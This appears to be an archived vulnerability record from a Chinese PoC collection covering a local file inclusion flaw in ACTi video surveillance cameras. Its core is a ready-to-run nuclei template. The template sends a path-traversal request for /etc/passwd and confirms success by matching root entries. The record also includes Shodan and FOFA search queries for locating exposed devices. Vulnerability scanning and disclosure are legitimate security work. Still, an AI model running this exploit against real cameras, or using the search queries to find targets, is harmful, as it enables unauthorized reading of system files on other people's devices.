---
title: 'acti-video-lfi: ACTi-Video Monitoring - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: acti
product: acti video monitoring
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/acti-video-lfi.yaml
biupoc_url: https://poc.biu.life/ti/0Nlp7XyVgA6av2W3M3AtUl90w29AdRvuPM8b4-s5XPxrhUozE8CaFALQVW_Ncvo-T-mot0gog9Ha0vHYKApVjZ0eoIR1NAgPyXMu0hfEN8JL
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/acti-panel.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://vulmon.com/searchpage?q=acti
---

# acti-video-lfi: ACTi-Video Monitoring - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0Nlp7XyVgA6av2W3M3AtUl90w29AdRvuPM8b4-s5XPxrhUozE8CaFALQVW_Ncvo-T-mot0gog9Ha0vHYKApVjZ0eoIR1NAgPyXMu0hfEN8JL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：acti video monitoring
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ACTI video surveillance has loopholes in reading any files

## PoC

```yaml
id: acti-video-lfi

info:
  name: ACTi-Video Monitoring - Local File Inclusion
  author: DhiyaneshDk
  severity: high
  description: |
    ACTI video surveillance has loopholes in reading any files
  reference:
    - https://www.cnblogs.com/hmesed/p/16292252.html
  classification:
    cpe: cpe:2.3:o:acti:camera_firmware:*:*:*:*:*:*:*:*
    cwe-id: CWE-23
  metadata:
    verified: true
    max-request: 1
    vendor: acti
    product: camera_firmware
    shodan-query: title:"Web Configurator"
    fofa-query: app="ACTi-视频监控"
  tags: acti,lfi,iot,video,monitoring,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/images/../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009a2cd80d21fb10071dea4ae88401c96bb21468f06970461bc282bd7cc7d3a69502210094a33b3692ca9ca93a59a1a6baa81aeed142f281195655d0f736a3d1b4d24ced:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_acti-video-lfi-acti-video-monitoring-local-file-inclusion.yaml`](../../pocs/2025/2025_acti-video-lfi-acti-video-monitoring-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/acti-video-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/acti-panel.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://vulmon.com/searchpage?q=acti
